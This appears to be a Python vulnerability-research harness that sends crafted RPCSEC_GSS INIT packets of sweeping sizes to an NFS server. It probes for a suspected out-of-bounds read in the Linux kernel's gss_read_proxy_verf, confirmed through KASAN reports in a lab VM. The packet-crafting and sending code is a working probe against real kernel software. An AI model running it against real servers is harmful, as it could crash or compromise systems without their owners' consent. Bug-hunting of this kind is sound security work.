#!/usr/bin/env python3
"""
gss-proxy-harness.py -- targeted harness for gss_read_proxy_verf() phase-2
page indexing (net/sunrpc/auth_gss/svcauth_gss.c).

Campaign 1b Target 1 (REPORT-campaign1b-sunrpc.md). The September 2026 fix
rewrote phase-1 (linear head -> token pages) in page-sized chunks. Phase-2
(request page array -> token pages) derives its SOURCE page index from
rq_arg.page_base + bytes copied, with no explicit bound against the
rq_arg.pages array size. This harness sweeps the layout parameters that
decide whether xdr_stream_remaining() can promise bytes that live outside
the page array (head/tail), which is the only way pgfrom escapes.

LAB ONLY -- KASAN VM running nfsd with gssproxy enabled (see vm-setup.md).

What to observe on the VM:
  dmesg | grep -B5 -A25 KASAN        # OOB READ in gss_read_proxy_verf
  Any slab corruption report is a Q1-Q7 triage item, not a finding yet.

Usage:
  python3 gss-proxy-harness.py <vm-ip> [--tcp-port 2049] [--udp-port 2049]
"""
import argparse, socket, struct, sys, time

RPCSEC_GSS_FLAVOR = 390003
GSS_PROC_INIT     = 1
NULL_PROC         = 0
NFS_PROGRAM       = 100003

def u32(v): return struct.pack(">I", v & 0xFFFFFFFF)
def opaque(b): return u32(len(b)) + b + b"\x00" * ((4 - len(b) % 4) % 4)

def gss_cred(gss_proc, seq=0, handle=b""):
    # struct rpc_gss_cred { u32 version=1; u32 proc; u32 seq; u32 service;
    #                      opaque handle<> }
    return opaque(struct.pack(">IIII", 1, gss_proc, seq, 0) + opaque(handle))

def rpc_call_gss_init(xid, token, service=1):
    """RPC call, NFS NULL proc, RPCSEC_GSS cred with INIT, token as args."""
    hdr  = u32(xid) + u32(0) + u32(2) + u32(NFS_PROGRAM) + u32(2) + u32(NULL_PROC)
    cred = opaque(u32(RPCSEC_GSS_FLAVOR) + gss_cred(GSS_PROC_INIT))
    hdr += cred + opaque(u32(0))          # cred, verf (AUTH_NONE sys empty)
    body = opaque(token)                  # struct rpc_gss_init_arg
    pkt  = hdr + body
    return u32(0x80000000 | len(pkt)) + pkt

def send_tcp(ip, port, pkt, timeout=6):
    try:
        s = socket.create_connection((ip, port), timeout)
        s.settimeout(timeout); s.sendall(pkt)
        try: r = s.recv(4096)
        except socket.timeout: r = b""
        s.close(); return r
    except OSError as e:
        return b"ERR:" + str(e).encode()

def send_udp(ip, port, pkt, timeout=6):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    s.sendto(pkt, (ip, port))
    try: r = s.recvfrom(4096)[0]
    except socket.timeout: r = b""
    s.close(); return r

def classify(resp):
    """Rough reply classification to steer the sweep."""
    if not resp or resp.startswith(b"ERR:"): return "no-reply/err"
    if len(resp) < 20: return "short"
    xid, mtype, rstat = struct.unpack_from(">III", resp, 0)
    if mtype != 1: return "non-reply"
    if rstat == 1:  return "RPC-auth-rejected"     # expected pre-gssproxy
    return "accepted(%d bytes)" % len(resp)        # gssproxy path engaged

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("ip")
    ap.add_argument("--tcp-port", type=int, default=2049)
    ap.add_argument("--udp-port", type=int, default=2049)
    ap.add_argument("--pause", type=float, default=0.05)
    args = ap.parse_args()

    xid = 0x41000000
    results = {}

    # Sweep matrix. Each cell probes a (transport, head-layout, token-size)
    # combination that changes where phase-2 starts copying from:
    #   token well past one page (forces phase-2 engagement on TCP),
    #   token just under / exactly at PAGE_SIZE boundaries,
    #   page_base is server-side; we cannot set it directly, but large
    #   records over TCP force nfsd to place the request across
    #   head+pages with nonzero page_base.
    P = 4096
    matrix = [
        ("udp",  P // 2), ("udp",  P - 4), ("udp",  P), ("udp", P + 8),
        ("udp",  2 * P),  ("udp",  3 * P + 100),
        ("tcp",  P // 2), ("tcp",  P - 4), ("tcp",  P), ("tcp", P + 4),
        ("tcp",  2 * P),  ("tcp",  2 * P + 512), ("tcp", 4 * P),
        ("tcp",  4 * P + 3), ("tcp", 8 * P + 1),
    ]
    print("[*] gss phase-2 sweep -> %s (check dmesg after)" % args.ip)
    for transport, tlen in matrix:
        xid += 1
        token = bytes((i * 7 + 11) & 0xFF for i in range(tlen))
        pkt = rpc_call_gss_init(xid, token)
        if transport == "tcp":
            resp = send_tcp(args.ip, args.tcp_port, pkt)
        else:
            resp = send_udp(args.ip, args.udp_port, pkt)
        verdict = classify(resp)
        results[(transport, tlen)] = verdict
        print("  %-3s token=%-7d -> %s" % (transport, tlen, verdict))
        time.sleep(args.pause)

    print("\n[*] Now on the VM: dmesg | grep -A25 KASAN")
    print("    A KASAN OOB READ whose alloc site is in_token->pages and whose")
    print("    access site is gss_read_proxy_verf phase-2 (the request-pages")
    print("    while-loop) is the candidate. Save the full report.")
    print("    All 'RPC-auth-rejected' verdicts mean gssproxy is not engaged;")
    print("    run rpc.gssd / gssproxy and retry before concluding anything.")
    accepted = sum(1 for v in results.values() if v.startswith("accepted"))
    print("\n[*] engaged paths: %d/%d" % (accepted, len(results)))

if __name__ == "__main__":
    main()
